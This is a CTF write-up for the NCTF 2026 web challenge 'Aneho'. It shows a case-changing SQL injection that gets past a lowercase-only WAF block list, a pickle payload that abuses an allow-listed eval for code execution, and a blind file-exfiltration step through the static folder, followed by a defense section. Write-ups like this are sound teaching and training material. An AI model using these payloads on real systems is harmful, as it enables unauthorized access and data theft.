---
title: "NCTF 2026: Aneho (WAF bypass SQLi + restricted pickle RCE)"
description: "Bypassing a WAF by changing letter case, then getting past a so-called restricted pickle."
date: 2026-11-30 11:00:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | NCTF 2026 (Togo National CTF) |
| **Category** | Web (hard) |
| **Flag** | `NCTF{6e12fca6f6d7c4fbb7f3464d}` |
| **Solved By** | **5KY11D01** |

---

![Aneho: overview](/assets/img/posts/nctf/nctf-aneho-01-brief.svg){: .shadow .rounded-10 }


### Aneho write-up

A "hardened" version of a clinic portal. Three announced defenses: strengthened auth, "restricted" note import, protected admin panel. The solution chains **three** steps.

#### Step 1: become admin via SQLi (bypassing the WAF)

At login, the query is:

```sql
SELECT * FROM users WHERE username = '<INPUT>' AND password = '<hash>'
```

A WAF blocks certain patterns... but **only in lower case**:

```python
blocked = ["' or ", "--", "union", "/*", "*/", ";"]
```

So we only need to **play with the case** (`UNION`, `' OR '`) to slip through. Since the password is compared **inside the SQL** (no bcrypt afterwards), we make the condition true for the `admin` row:

```
username = admin' OR '1'='1
password = x
```

The admin row is returned, session `is_admin = 1`.

> Useful detail: for a **UNION** injection without a comment (which is blocked), balance the quotes with `... WHERE ''='`. The column count is found by trial; here five: `user_id, username, password, is_admin, ward_slot`.
{: .prompt-info }

#### Step 2: RCE through "restricted" `pickle`

The import `/dashboard?note=<base64>` passes the data to a `RestrictedUnpickler`: an **allow-list** of permitted globals. The problem: the allow-list contains **`builtins.eval`**. The `find_class` filter only checks `GLOBAL` opcodes, **not** what runs *inside* `eval`. So we get full Python RCE through the `REDUCE` opcode:

```python
import pickle, base64
class Ev:
    def __init__(self, e): self.e = e
    def __reduce__(self):
        return (eval, (self.e,))   # eval is allow-listed -> permitted
payload = base64.b64encode(pickle.dumps(Ev("__import__('os').getcwd()"))).decode()
```

Since `eval` is a builtin, from it we can call `exec`, `open`, `__import__`, and so on.

#### Step 3: exfiltration (blind RCE)

The response only returns "note accepted": the RCE is **blind**. So we write the result into the **`static/`** folder (served over HTTP) and read it back:

```python
code = "exec(\"import os\\nopen('static/out.txt','w').write(open('/app/app.py').read())\")"
# send eval(code) through the pickle, then:
# curl https://<instance>/static/out.txt
```

Dumping the process environment, the flag appears directly:

```
FLAG=NCTF{6e12fca6f6d7c4fbb7f3464d}
```

> The "intended" alternative path was an **SSTI** on `/admin?name=` (the parameter is concatenated then rendered by a Jinja `SandboxedEnvironment` with `read_note` exposed), but the `pickle -> eval` chain gives the flag faster.
{: .prompt-tip }

#### The logic behind the challenge

Aneho is a lesson on **half-measure security**. Each defense *looks* correct: there is a WAF, the unpickling is "restricted", Jinja is "sandboxed". But each has an implementation flaw: the WAF is **case-sensitive**, the unpickler allow-list lets **`eval`** through (which defeats the whole point of restriction), and the admin authorization rests on a session that SQLi can forge. The message: an incomplete deny-list or an over-broad allow-list **does not protect you**; security is reasoned about what is *allowed*, not about what you *thought* you forbade.

#### How to defend against it

WAF: do not rely on pattern filtering; use **parameterized queries** (the SQLi disappears on its own). Unpickling: **do not deserialize `pickle` from user input**; if you insist on a restricted unpickler, allow **only** inert data types (`str`, `int`, `list`, `dict`) and **never** an executable like `eval`, `exec`, or `getattr`. SSTI: never concatenate input into a template (`render_template_string(... + user_input)`); pass data as **context variables** with auto-escaping. And least privilege: the flag should not sit in the environment of a process reachable by RCE, nor in a statically-served folder.


![Aneho: exploit run](/assets/img/posts/nctf/nctf-aneho-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **5KY11D01***
